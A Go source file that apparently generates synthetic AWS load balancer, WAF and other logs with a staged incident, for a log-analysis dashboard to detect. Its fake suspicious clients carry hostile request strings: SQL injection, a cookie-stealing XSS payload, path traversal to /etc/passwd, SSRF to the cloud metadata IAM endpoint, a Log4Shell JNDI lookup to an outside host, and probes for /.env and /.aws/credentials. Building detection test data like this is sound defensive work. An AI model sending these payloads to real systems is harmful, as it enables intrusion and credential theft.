// Package sample writes synthetic AWS logs laid out the way S3 stores them.
package sample

import (
	"fmt"
	"hash/fnv"
	"math"
	"math/rand"
	"path/filepath"
	"slices"
	"strings"
	"time"
)

const (
	account = "123456789012"
	region  = "us-east-1"
	lb      = "app/demo-alb/50dc6c495c0c9188"
)

var (
	targetGroup = fmt.Sprintf("arn:aws:elasticloadbalancing:%s:%s:targetgroup/demo-targets/73e2d6bc24d8a067", region, account)
	cert        = fmt.Sprintf("arn:aws:acm:%s:%s:certificate/12345678-1234-1234-1234-123456789012", region, account)
	paths       = []struct {
		verb, path string
		base       float64
	}{
		{"GET", "/", 0.010}, {"GET", "/api/items", 0.045}, {"GET", "/api/items/42", 0.020},
		{"POST", "/api/orders", 0.180}, {"GET", "/api/search?q=shoes&page=2", 0.350},
		{"GET", "/static/app.js", 0.002}, {"GET", "/health", 0.001}, {"PUT", "/api/profile", 0.090},
	}
	agents = []string{
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36",
		"Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
		"curl/8.7.1", "ELB-HealthChecker/2.0", "python-requests/2.32.3",
	}
	// Two sets of targets, swapped by a deploy every day at deployAt.
	targetSets = [2][]string{{"10.0.1.15", "10.0.2.27", "10.0.3.41"}, {"10.0.1.52", "10.0.2.63", "10.0.3.74"}}
)

const tsLayout = "2006-01-02T15:04:05.000000Z"

func pick[T any](r *rand.Rand, xs []T) T { return xs[r.Intn(len(xs))] }

// Line returns one synthetic ALB log line for a response sent at ts.
func Line(r *rand.Rand, ts time.Time) string { return line(r, ts, false) }

// The incident Write stages on the last day, so the dashboard has something
// to find: one target stops answering (502s and 504s) and the others slow
// down under the extra load.
const (
	incidentStart = 14*time.Hour + 5*time.Minute
	incidentLen   = 30 * time.Minute
)

// A rolling deploy every day from deployAt replaces the targets, one a
// minute for deployLen, so the dashboard marks a deploy just before the
// incident (and on every other day, a deploy with nothing after it).
const (
	deployAt  = 13*time.Hour + 55*time.Minute
	deployLen = 3 * time.Minute
)

// targetsAt is who answers requests at ts.
func targetsAt(ts time.Time) []string {
	ts = ts.UTC()
	day := ts.Truncate(24 * time.Hour)
	set := (day.Unix() / 86400) % 2
	since := ts.Sub(day.Add(deployAt))
	if since < 0 {
		return targetSets[set]
	}
	if since >= deployLen {
		return targetSets[1-set]
	}
	// Mid-deploy: the first n targets are new.
	n := int(since/time.Minute) + 1
	return append(append([]string{}, targetSets[1-set][:n]...), targetSets[set][n:]...)
}

func line(r *rand.Rand, ts time.Time, incident bool) string {
	s, _ := albLine(r, ts, incident)
	return s
}

// albHit is a request as a WAF in front of the load balancer saw it.
type albHit struct {
	at                        time.Time
	client, verb, path, agent string
	root                      string // X-Ray root of the trace ID
	// And the connection it came on, for the connection logs.
	port                  int
	scheme, proto, cipher string
	connID                string
	// And how it went, for what the application logged.
	status string
	took   time.Duration // what the target took; negative if it never answered
}

// albLine is line, and the request it logs.
// legacyClient is an old integration that calls now and then on TLS 1.0,
// the kind a stricter TLS policy would cut off.
const (
	legacyClient = "198.51.100.23"
	legacyAgent  = "Java/1.7.0_80"
)

// tlsFor picks a client's TLS version and cipher from its address, not the
// random source, so the rest of the logs stay as they were drawn: most on
// TLS 1.3 or 1.2, and a few old clients on TLS 1.0 and 1.1 or CBC ciphers,
// for the TLS panels to find.
func tlsFor(client string) (cipher, proto string) {
	if client == legacyClient {
		return "AES128-SHA", "TLSv1"
	}
	h := fnv.New32a()
	h.Write([]byte(client))
	switch x := h.Sum32() % 1000; {
	case x < 5:
		return "AES128-SHA", "TLSv1"
	case x < 20:
		return "ECDHE-RSA-AES128-SHA", "TLSv1.1"
	case x < 40:
		return "ECDHE-RSA-AES128-SHA256", "TLSv1.2"
	case x < 450:
		return "ECDHE-RSA-AES128-GCM-SHA256", "TLSv1.2"
	}
	return "TLS_AES_128_GCM_SHA256", "TLSv1.3"
}

func albLine(r *rand.Rand, ts time.Time, incident bool) (string, albHit) {
	p := pick(r, paths)
	scheme := pick(r, []string{"https", "https", "https", "http"})
	port := 443
	if scheme == "http" {
		port = 80
	}
	client := fmt.Sprintf("%d.%d.%d.%d", 1+r.Intn(223), r.Intn(256), r.Intn(256), 1+r.Intn(254))
	if r.Float64() < 0.02 {
		client = fmt.Sprintf("2001:db8::%x", 1+r.Intn(9999))
	}
	if ts.Unix()%97 == 0 { // by the clock, not a draw: the rest stays the same
		client = legacyClient
	}
	targets := targetsAt(ts)
	target := pick(r, targets)
	var elbCode, tgtCode, targetS, tgtField, reqS, respS, errReason string
	slow := 1.0
	if incident {
		slow = 4
	}
	switch x := r.Float64(); {
	case incident && target == targets[2] && x < 0.75:
		elbCode, tgtCode, targetS, tgtField, reqS, respS = "502", "-", "-1", target+":8080", "0.000", "-1"
		errReason = "TargetConnectionError"
		if x < 0.25 {
			elbCode, errReason = "504", "-"
		}
	case x < 0.01: // client closed the connection before the target answered
		elbCode, tgtCode, targetS, tgtField, reqS, respS, errReason = "460", "-", "-1", "-", "-1", "-1", "-"
	case x < 0.03:
		elbCode, tgtCode, targetS, tgtField = "502", "-", "-1", target+":8080"
		reqS, respS, errReason = "0.000", "-1", "TargetConnectionError"
	default:
		w := r.Intn(100)
		switch {
		case w < 80:
			tgtCode = "200"
		case w < 85:
			tgtCode = "201"
		case w < 93:
			tgtCode = "304"
		case w < 98:
			tgtCode = "404"
		default:
			tgtCode = "500"
		}
		elbCode = tgtCode
		targetS = fmt.Sprintf("%.3f", math.Max(0.001, math.Exp(r.NormFloat64()*0.6)*p.base*slow))
		tgtField, reqS, respS, errReason = target+":8080", "0.000", "0.000", "-"
	}
	var secs float64
	fmt.Sscan(targetS, &secs)
	created := ts.Add(-time.Duration(math.Max(0, secs) * float64(time.Second)))
	cipher, proto := tlsFor(client)
	domain, certF := `"shop.example.com"`, `"`+cert+`"`
	if scheme == "http" {
		cipher, proto, domain, certF = "-", "-", `"-"`, `"-"`
	}
	typ := scheme
	if scheme == "https" && r.Float64() < 0.3 {
		typ = "h2"
	}
	// Drawn in the order the fields need them, so the logs stay as they were.
	var agent, root string
	pickAgent := func() string {
		agent = pick(r, agents)
		if client == legacyClient {
			agent = legacyAgent
		}
		return agent
	}
	newRoot := func() string { root = fmt.Sprintf("1-%08x-%024x", ts.Unix(), r.Uint64()); return root }
	var cport int
	var connID string
	clientAddr := func() string { cport = 1024 + r.Intn(64512); return fmt.Sprintf("%s:%d", client, cport) }
	newConn := func() string { connID = fmt.Sprintf("TID_%016x", r.Uint64()); return connID }
	fields := []string{
		typ, ts.UTC().Format(tsLayout), lb,
		clientAddr(), tgtField,
		reqS, targetS, respS, elbCode, tgtCode,
		fmt.Sprint(100 + r.Intn(1900)), fmt.Sprint(200 + r.Intn(49800)),
		fmt.Sprintf(`"%s %s://shop.example.com:%d%s HTTP/1.1"`, p.verb, scheme, port, p.path),
		`"` + pickAgent() + `"`, cipher, proto, targetGroup,
		`"Root=` + newRoot() + `"`, domain, certF, fmt.Sprint(r.Intn(3)),
		created.UTC().Format(tsLayout), `"forward"`, `"-"`, `"` + errReason + `"`,
		`"` + tgtField + `"`, `"` + tgtCode + `"`, `"-"`, `"-"`, newConn(),
		`"-"`, `"-"`, `"-"`,
	}
	return strings.Join(fields, " "), albHit{at: created, client: client, verb: p.verb, path: p.path, agent: agent, root: root,
		port: cport, scheme: scheme, proto: proto, cipher: cipher, connID: connID, status: tgtCode, took: time.Duration(secs * float64(time.Second))}
}

// Options control Write.
type Options struct {
	Days        int
	Rows        int // per format
	Seed        int64
	FilesPerDay int
	End         time.Time // last day; default 2026-12-15
	Format      string    // one of Formats, or "all"; default alb
	// Scanners adds a few suspicious clients to the ALB logs' last day, in
	// a file of their own: a scanning tool probing for secrets and admin
	// pages (one is answered), a client guessing passwords until one works,
	// a burst, and clients that walk through the orders or take far more
	// data than the others. The scanning tool comes by on the days before
	// too, for a minute. The network's logs get a server that was broken
	// into, and CloudTrail's an access key used from elsewhere. Nginx's, the
	// proxies' and Cloudflare's get the same clients as the ALB's. The
	// application's say whose logins theirs were.
	Scanners bool
}

// Write creates logs under dir, laid out as AWS writes them, and returns
// their paths.
func Write(dir string, o Options) ([]string, error) {
	if o.Days <= 0 {
		o.Days = 3
	}
	if o.Rows <= 0 {
		o.Rows = 10000
	}
	if o.FilesPerDay <= 0 {
		o.FilesPerDay = 4
	}
	if o.End.IsZero() {
		o.End = time.Date(2026, 12, 15, 0, 0, 0, 0, time.UTC)
	}
	formats := []string{"alb"}
	switch {
	case o.Format == "all":
		formats = Formats
	case o.Format != "":
		if _, ok := layouts[o.Format]; !ok && !slices.Contains(Formats, o.Format) {
			return nil, fmt.Errorf("no sample for log format %q: use one of %s, or all", o.Format, strings.Join(Formats, ", "))
		}
		formats = []string{o.Format}
	}
	r := rand.New(rand.NewSource(o.Seed))
	// With both ALB and WAF logs, the WAF also logs every request it let
	// through to the load balancer, under the request's trace ID, as AWS
	// does. Its own random numbers keep the other logs as they were.
	link := slices.Contains(formats, "alb") && slices.Contains(formats, "waf")
	lr := rand.New(rand.NewSource(o.Seed + 1))
	// With both, the connection logs have the connections the access logs'
	// requests came on, under the same conn_trace_id.
	connLink := slices.Contains(formats, "alb") && slices.Contains(formats, "alb-conn")
	cr := rand.New(rand.NewSource(o.Seed + 4))
	// With CloudWatch Logs too, what the applications behind the load
	// balancer and the API logged about some of the requests, by their IDs.
	cwLink := slices.Contains(formats, "cloudwatch")
	wr := rand.New(rand.NewSource(o.Seed + 7))
	people := homes{}
	perFile := max(1, o.Rows/(o.Days*o.FilesPerDay))
	var written []string
	for _, format := range formats {
		if format == "cloudtrail" {
			// One JSON document a file. Its own random numbers keep the
			// other logs as they were.
			ps, err := writeCloudTrail(dir, rand.New(rand.NewSource(o.Seed+3)), o, perFile)
			written = append(written, ps...)
			if err != nil {
				return written, err
			}
			continue
		}
		if format == "cloudwatch" {
			ps, err := writeCloudWatch(dir, rand.New(rand.NewSource(o.Seed+5)), o, perFile)
			written = append(written, ps...)
			if err != nil {
				return written, err
			}
			continue
		}
		if format == "guardduty" {
			ps, err := writeGuardDuty(dir, rand.New(rand.NewSource(o.Seed+12)), o)
			written = append(written, ps...)
			if err != nil {
				return written, err
			}
			continue
		}
		if format == "securityhub" {
			ps, err := writeSecurityHub(dir, rand.New(rand.NewSource(o.Seed+13)), o)
			written = append(written, ps...)
			if err != nil {
				return written, err
			}
			continue
		}
		if format == "alb-health" {
			ps, err := writeHealthLogs(dir, rand.New(rand.NewSource(o.Seed+6)), o, perFile)
			written = append(written, ps...)
			if err != nil {
				return written, err
			}
			continue
		}
		if format == "alb-conn" {
			if connLink {
				continue // written with the access logs
			}
			ps, err := writeConnStandalone(dir, cr, o, perFile)
			written = append(written, ps...)
			if err != nil {
				return written, err
			}
			continue
		}
		lay := layouts[format]
		var hits []albHit
		var calls []apiCall
		if format == "apigw" && cwLink {
			lay.line = func(r *rand.Rand, ts time.Time, incident bool) string {
				s, c := apigwEntry(r, ts, incident)
				calls = append(calls, c)
				return s
			}
		}
		if format == "alb" && (link || connLink || cwLink) {
			lay.line = func(r *rand.Rand, ts time.Time, incident bool) string {
				s, h := albLine(r, ts, incident)
				hits = append(hits, h)
				return s
			}
		}
		for d := 0; d < o.Days; d++ {
			day := o.End.AddDate(0, 0, d-o.Days+1)
			span := 24 * time.Hour / time.Duration(o.FilesPerDay)
			for i := 0; i < o.FilesPerDay; i++ {
				start := day.Add(time.Duration(i) * span)
				stamps := make([]time.Time, perFile)
				for j := range stamps {
					stamps[j] = start.Add(time.Duration(r.Int63n(int64(span))))
				}
				sortTimes(stamps)
				var inc [2]time.Time
				if d == o.Days-1 {
					inc = [2]time.Time{day.Add(incidentStart), day.Add(incidentStart + incidentLen)}
				}
				if lay.lineAt != nil {
					// A file of each kind, with every kinds'th line.
					for k := 0; k < lay.kinds; k++ {
						var ks []time.Time
						for j := k; j < len(stamps); j += lay.kinds {
							ks = append(ks, stamps[j])
						}
						fl := lay
						fl.line = lay.lineAt(k)
						p := filepath.Join(dir, lay.path(r, day, start, k))
						if err := writeFile(p, fl, r, ks, inc); err != nil {
							return written, err
						}
						written = append(written, p)
					}
					continue
				}
				path := filepath.Join(dir, lay.path(r, day, start, i))
				if err := writeFile(path, lay, r, stamps, inc); err != nil {
					return written, err
				}
				written = append(written, path)
				if len(hits) > 0 && link {
					p, err := writeWAFAllows(dir, lr, day, start, i, hits)
					if err != nil {
						return written, err
					}
					written = append(written, p)
				}
				if len(hits) > 0 && connLink {
					p, err := writeConnLogs(dir, cr, day, start, span, i, hits, o.End)
					if err != nil {
						return written, err
					}
					written = append(written, p)
				}
				if cwLink && len(hits)+len(calls) > 0 {
					p, err := writeCWLinked(dir, wr, start, i, hits, calls, people)
					if err != nil {
						return written, err
					}
					if p != "" {
						written = append(written, p)
					}
				}
				hits, calls = hits[:0], calls[:0]
			}
			if format == "alb" && o.Scanners && d == o.Days-1 {
				// Their own random numbers, so the other logs stay as they were.
				p, err := writeScanners(dir, rand.New(rand.NewSource(o.Seed+2)), day, o.FilesPerDay)
				if err != nil {
					return written, err
				}
				written = append(written, p)
			} else if format == "alb" && o.Scanners {
				p, err := writeEarlier(dir, rand.New(rand.NewSource(o.Seed+100+int64(d))), day, o.FilesPerDay)
				if err != nil {
					return written, err
				}
				written = append(written, p)
			}
			if format == "alb" && o.Scanners {
				reads := recordReads(day, d == o.Days-1)
				if o.Days >= manyFrom {
					reads = append(reads, manyReads(day, d == o.Days-1)...)
				}
				p, err := writeReqs(dir, rand.New(rand.NewSource(o.Seed+300+int64(d))), day, o.FilesPerDay, reads)
				if err != nil {
					return written, err
				}
				written = append(written, p)
			}
			if o.Scanners && visitors[format] != nil {
				p, err := writeVisitors(dir, format, rand.New(rand.NewSource(o.Seed+200+int64(d))), day, o.FilesPerDay, d == o.Days-1)
				if err != nil {
					return written, err
				}
				written = append(written, p)
			}
			if o.Scanners && d == o.Days-1 {
				p, err := writeIntruder(dir, format, rand.New(rand.NewSource(o.Seed+8)), day, o.FilesPerDay)
				if err != nil {
					return written, err
				}
				if p != "" {
					written = append(written, p)
				}
			}
		}
	}
	return written, nil
}

// The suspicious clients Write adds with Scanners. 203.0.113.13 is also
// among the clients the sample WAF blocks.
const (
	scannerIP  = "203.0.113.13"
	guesserIP  = "192.0.2.44"
	burstIP    = "198.51.100.150"
	scannerUA  = "Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))"
	scannerAt  = 3*time.Hour + 12*time.Minute
	guesserAt  = 8 * time.Hour
	burstAt    = 9*time.Hour + 40*time.Minute
	burstCount = 400
	// A crawler that says it is Googlebot from an address in AWS, and the
	// real one, from one of Google's: told apart with the crawler lists
	// (local-athena ipranges download).
	fakeBotIP = "3.88.14.201"
	realBotIP = "66.249.66.1"
	botUA     = "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
	// Someone trying attacks by hand, with a browser's user agent.
	attackerIP = "198.51.100.66"
	attackerAt = 11*time.Hour + 5*time.Minute
	firefoxUA  = "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0"
	// Credential stuffing: 40 addresses, one user agent, three tries each.
	stuffAt      = 13 * time.Hour
	stuffClients = 40
	appUA        = "ShopApp/3.2 (iPhone; iOS 17.5)"
	// One that opens order after order, and one that takes every export.
	walkerIP = "198.51.100.77"
	walkerAt = 16*time.Hour + 20*time.Minute
	takerIP  = "198.51.100.88"
	takerAt  = 17*time.Hour + 45*time.Minute
	// One that turns the catalogue's pages at an even pace all evening, and
	// 16 of one network that share out the invoices, each too few to notice.
	steadyIP    = "198.51.100.111"
	steadyAt    = 18*time.Hour + 30*time.Minute
	steadyPages = 95
	sharersNet  = "198.51.100."
	sharersFrom = 160
	sharers     = 16
	sharersAt   = 5 * time.Hour
	// Someone looking for an old admin page (--trap-paths "/old-admin/*"),
	// and a login from an address of AWS's in Frankfurt (--countries US).
	snooperIP = "203.0.113.210"
	snooperAt = 12*time.Hour + 25*time.Minute
	abroadIP  = "3.120.0.10"
	abroadAt  = 22*time.Hour + 47*time.Minute
	// Someone who tries to smuggle requests past the load balancer.
	smugglerIP = "203.0.113.222"
	smugglerAt = 20*time.Hour + 10*time.Minute
	// A token for the leaky app's URLs: a JWT's look, nothing in it.
	sampleJWT = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJzYW1wbGUtdXNlciJ9.c2FtcGxlLXNpZ25hdHVyZQ"
)

// attacks are the attacker's requests: path, status and user agent (""
// for firefoxUA). Two SQL injections got a 200 and a 500.
var attacks = []struct{ path, status, agent string }{
	{"/products?id=42%27%20OR%20%271%27%3D%271", "200", ""},
	{"/products?id=42+union+all+select+null,version()--", "500", ""},
	{"/api/search?q=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E", "200", ""},
	{"/download?file=..%2F..%2F..%2F..%2Fetc%2Fpasswd", "400", ""},
	{"/api/fetch?url=http://169.254.169.254/latest/meta-data/iam/", "403", ""},
	{"/hello?name={{7*7}}", "200", ""},
	{"/", "404", "${jndi:ldap://203.0.113.99:1389/a}"},
}

var probes = []string{"/.env", "/.git/config", "/wp-login.php", "/wp-admin/install.php", "/xmlrpc.php", "/phpmyadmin/",
	"/.aws/credentials", "/server-status", "/actuator/env", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
	"/cgi-bin/luci", "/config.php.bak", "/backup.zip", "/.DS_Store", "/admin/.env", "/api/.env"}

// smuggles are how the smuggler's requests were written, as the load
// balancer calls it: a Severe one it answers 400 itself.
var smuggles = []struct{ class, reason, status string }{
	{"Ambiguous", "BothTeClPresent", "200"}, {"Severe", "SuspiciousTeClPresent", "400"}, {"Severe", "MultipleContentLength", "400"},
	{"Ambiguous", "SuspiciousHeader", "405"}, {"Severe", "BadContentLength", "400"}, {"Ambiguous", "BothTeClPresent", "404"},
}

// A req is one request of a suspicious client.
type req struct {
	at                        time.Time
	client, verb, path, agent string
	status                    string
	sent                      int    // bytes; 0: a few, at random
	class, reason             string // how it was written, "" for - (nothing odd)
}

// writeEarlier writes what the scanner asked for on a day before the last:
// it comes back every day.
func writeEarlier(dir string, r *rand.Rand, day time.Time, files int) (string, error) {
	return writeReqs(dir, r, day, files, earlier(r, day))
}

func earlier(r *rand.Rand, day time.Time) (reqs []req) {
	for i := range 6 {
		reqs = append(reqs, req{at: day.Add(scannerAt + time.Duration(r.Intn(3600)+i*9)*time.Second), client: scannerIP, verb: "GET",
			path: probes[(i+day.Day())%len(probes)], agent: scannerUA, status: "404"})
	}
	return reqs
}

// writeScanners writes the suspicious clients' requests as one more ALB log
// file for day.
func writeScanners(dir string, r *rand.Rand, day time.Time, files int) (string, error) {
	return writeReqs(dir, r, day, files, suspicious(r, day))
}

// suspicious are the requests of the clients Write adds with Scanners, and of
// some more that come with them.
func suspicious(r *rand.Rand, day time.Time) (reqs []req) {
	for i := 0; i < 3*len(probes); i++ { // three passes over the probes, in three minutes
		status := "404"
		if r.Intn(5) == 0 {
			status = "403"
		}
		reqs = append(reqs, req{day.Add(scannerAt + time.Duration(i)*time.Duration(3*time.Minute)/time.Duration(3*len(probes))),
			scannerIP, "GET", probes[i%len(probes)], scannerUA, status, 0, "", ""})
	}
	for i := 0; i < 120; i++ { // a password every minute for two hours
		reqs = append(reqs, req{day.Add(guesserAt + time.Duration(i)*time.Minute + time.Duration(r.Intn(30))*time.Second),
			guesserIP, "POST", "/api/login", agents[1], "401", 0, "", ""})
	}
	for i := 0; i < burstCount; i++ { // 400 searches in two minutes
		reqs = append(reqs, req{day.Add(burstAt + time.Duration(i)*300*time.Millisecond),
			burstIP, "GET", fmt.Sprintf("/api/search?q=item%d", i), "python-requests/2.32.3", "200", 0, "", ""})
	}
	for i, a := range attacks { // a minute apart
		agent := a.agent
		if agent == "" {
			agent = firefoxUA
		}
		reqs = append(reqs, req{day.Add(attackerAt + time.Duration(i)*time.Minute), attackerIP, "GET", a.path, agent, a.status, 0, "", ""})
	}
	for i := 0; i < 60; i++ { // ordinary logins through the day, now and then a typo first
		ip := fmt.Sprintf("192.0.2.%d", 100+i)
		at := day.Add(time.Duration(i)*20*time.Minute + time.Duration(r.Intn(600))*time.Second)
		if i%10 == 3 {
			reqs = append(reqs, req{at, ip, "POST", "/api/login", agents[0], "401", 0, "", ""})
			at = at.Add(20 * time.Second)
		}
		reqs = append(reqs, req{at, ip, "POST", "/api/login", agents[0], "200", 0, "", ""})
	}
	for c := 0; c < stuffClients; c++ { // one of 120 tries gets in
		ip := fmt.Sprintf("203.0.113.%d", 100+c)
		for k := 0; k < 3; k++ {
			status := "401"
			if c == 17 && k == 2 {
				status = "200"
			}
			reqs = append(reqs, req{day.Add(stuffAt + time.Duration(c)*time.Minute + time.Duration(k*7+r.Intn(5))*time.Second),
				ip, "POST", "/api/login", firefoxUA, status, 0, "", ""})
		}
	}
	// URLs that carry what they shouldn't: an app's token, email
	// addresses, a key in a report link, a password in a form sent by GET.
	for i := 0; i < 30; i++ {
		reqs = append(reqs, req{day.Add(time.Duration(i)*45*time.Minute + time.Duration(r.Intn(900))*time.Second),
			fmt.Sprintf("198.51.100.%d", 200+i%6), "GET", "/api/orders?access_token=" + sampleJWT, appUA, "200", 0, "", ""})
	}
	for i, who := range []string{"ann", "bo", "cy", "di"} {
		reqs = append(reqs, req{day.Add(10*time.Hour + time.Duration(i)*37*time.Minute), fmt.Sprintf("192.0.2.%d", 170+i), "GET",
			"/password-reset?email=" + who + "%40example.com", agents[2], "200", 0, "", ""})
	}
	reqs = append(reqs, req{day.Add(6*time.Hour + 30*time.Minute), "10.0.5.20", "GET", "/api/report.csv?api_key=AKIAIOSFODNN7EXAMPLE&month=11", "curl/8.7.1", "200", 0, "", ""},
		req{day.Add(6*time.Hour + 31*time.Minute), "10.0.5.20", "GET", "/api/report.csv?api_key=AKIAIOSFODNN7EXAMPLE&month=12", "curl/8.7.1", "200", 0, "", ""},
		req{day.Add(15*time.Hour + 2*time.Minute), "192.0.2.180", "GET", "/legacy/login?user=ann&password=hunter2", agents[1], "302", 0, "", ""})
	for i := 0; i < 96; i++ { // two crawlers, through the day
		for _, ip := range []string{realBotIP, fakeBotIP} {
			reqs = append(reqs, req{day.Add(time.Duration(i)*15*time.Minute + time.Duration(r.Intn(600))*time.Second),
				ip, "GET", pick(r, []string{"/", "/products", "/products/42", "/about", "/blog/launch", "/sitemap.xml"}), botUA, "200", 0, "", ""})
		}
	}
	// What got through: a file the scanner found, and the password at last.
	reqs = append(reqs, req{day.Add(scannerAt + 4*time.Minute), scannerIP, "GET", "/.git/HEAD", scannerUA, "200", 23, "", ""},
		req{day.Add(guesserAt + 2*time.Hour + 5*time.Second), guesserIP, "POST", "/api/login", agents[1], "200", 0, "", ""})
	for i := 0; i < 90; i++ { // three orders a second, each the next number
		status := "200"
		if i%15 == 7 {
			status = "404"
		}
		reqs = append(reqs, req{day.Add(walkerAt + time.Duration(i)*333*time.Millisecond), walkerIP, "GET",
			fmt.Sprintf("/api/orders/%d", 81200+i), firefoxUA, status, 0, "", ""})
	}
	for i := 0; i < 48; i++ { // about 240 MB in twelve minutes
		reqs = append(reqs, req{day.Add(takerAt + time.Duration(i)*15*time.Second), takerIP, "GET",
			fmt.Sprintf("/exports/customers-%d-%02d.csv", 2023+i/12, 1+i%12), firefoxUA, "200", 5_000_000 + i*1000, "", ""})
	}
	for i, at := 0, day.Add(steadyAt); i < steadyPages; i++ { // a page every two minutes or so
		reqs = append(reqs, req{at, steadyIP, "GET", fmt.Sprintf("/products?page=%d", i+1), firefoxUA, "200", 0, "", ""})
		at = at.Add(time.Duration(105+i*17%31) * time.Second)
	}
	for c := 0; c < sharers; c++ { // ten invoices each, over an hour and a half
		for k := 0; k < 10; k++ {
			reqs = append(reqs, req{day.Add(sharersAt + time.Duration(c*5+k*k)*time.Minute/2 + time.Duration(k*13)*time.Second),
				fmt.Sprintf("%s%d", sharersNet, sharersFrom+c), "GET", fmt.Sprintf("/api/invoices/%d", 5100+c+k*sharers), agents[c%3], "200", 0, "", ""})
		}
	}
	reqs = append(reqs, req{day.Add(snooperAt), snooperIP, "GET", "/old-admin/login", firefoxUA, "404", 0, "", ""},
		req{day.Add(abroadAt), abroadIP, "POST", "/api/login", agents[2], "200", 0, "", ""},
		req{day.Add(abroadAt + 20*time.Second), abroadIP, "GET", "/api/account", agents[2], "200", 0, "", ""})
	for i := range 3 * len(smuggles) { // three rounds, in half an hour
		s := smuggles[i%len(smuggles)]
		reqs = append(reqs, req{at: day.Add(smugglerAt + time.Duration(i)*100*time.Second), client: smugglerIP, verb: "POST", path: "/", agent: firefoxUA,
			status: s.status, class: s.class, reason: s.reason})
	}
	// Odd in a way that harms nobody: some software sends no better.
	reqs = append(reqs, req{at: day.Add(14 * time.Hour), client: "10.0.5.21", verb: "GET", path: "/products", agent: "curl/8.7.1", status: "200", class: "Acceptable", reason: "GetHeadZeroContentLength"})
	return reqs
}

// writeReqs writes requests as one more ALB log file for day.
func writeReqs(dir string, r *rand.Rand, day time.Time, files int, reqs []req) (string, error) {
	slices.SortFunc(reqs, func(a, b req) int { return a.at.Compare(b.at) })
	stamps := make([]time.Time, len(reqs))
	for i, q := range reqs {
		stamps[i] = q.at
	}
	alb := layouts["alb"]
	path := filepath.Join(dir, alb.path(r, day, day.Add(scannerAt), files))
	k := 0
	lay := layout{gzip: true, line: func(r *rand.Rand, ts time.Time, _ bool) string {
		q := reqs[k]
		k++
		target := pick(r, targetsAt(ts)) + ":8080"
		secs := fmt.Sprintf("%.3f", 0.002+r.Float64()*0.02)
		sent := 200 + r.Intn(2000)
		if q.sent > 0 {
			sent = q.sent
		}
		class, reason, tstatus := "-", "-", q.status
		if q.class != "" {
			class, reason = q.class, q.reason
		}
		if class == "Severe" {
			target, secs, tstatus = "-", "-1", "-"
		}
		return strings.Join([]string{
			"https", ts.UTC().Format(tsLayout), lb, fmt.Sprintf("%s:%d", q.client, 1024+r.Intn(64512)), target,
			"0.000", secs, "0.000", q.status, tstatus, fmt.Sprint(100 + r.Intn(400)), fmt.Sprint(sent),
			fmt.Sprintf(`"%s https://shop.example.com:443%s HTTP/1.1"`, q.verb, q.path), `"` + q.agent + `"`,
			"ECDHE-RSA-AES128-GCM-SHA256", "TLSv1.2", targetGroup,
			fmt.Sprintf(`"Root=1-%08x-%024x"`, ts.Unix(), r.Uint64()), `"shop.example.com"`, `"` + cert + `"`, "0",
			ts.UTC().Format(tsLayout), `"forward"`, `"-"`, `"-"`, `"` + target + `"`, `"` + tstatus + `"`, `"` + class + `"`, `"` + reason + `"`,
			fmt.Sprintf("TID_%016x", r.Uint64()), `"-"`, `"-"`, `"-"`,
		}, " ")
	}}
	return path, writeFile(path, lay, r, stamps, [2]time.Time{})
}

// writeWAFAllows writes the WAF's ALLOW entries for requests that reached
// the load balancer, as a WAF log file of their own.
func writeWAFAllows(dir string, r *rand.Rand, day, start time.Time, i int, hits []albHit) (string, error) {
	waf := layouts["waf"]
	path := filepath.Join(dir, waf.path(r, day, start, i))
	stamps := make([]time.Time, len(hits))
	for k, h := range hits {
		stamps[k] = h.at
	}
	k := 0
	lay := layout{gzip: true, line: func(r *rand.Rand, ts time.Time, _ bool) string {
		h := hits[k]
		k++
		q := request{client: h.client, verb: h.verb, path: h.path, agent: h.agent}
		return wafJSON(r, ts, q, pick(r, countries), "ALLOW", "Default_Action", "REGULAR", "", "", h.root)
	}}
	return path, writeFile(path, lay, r, stamps, [2]time.Time{})
}
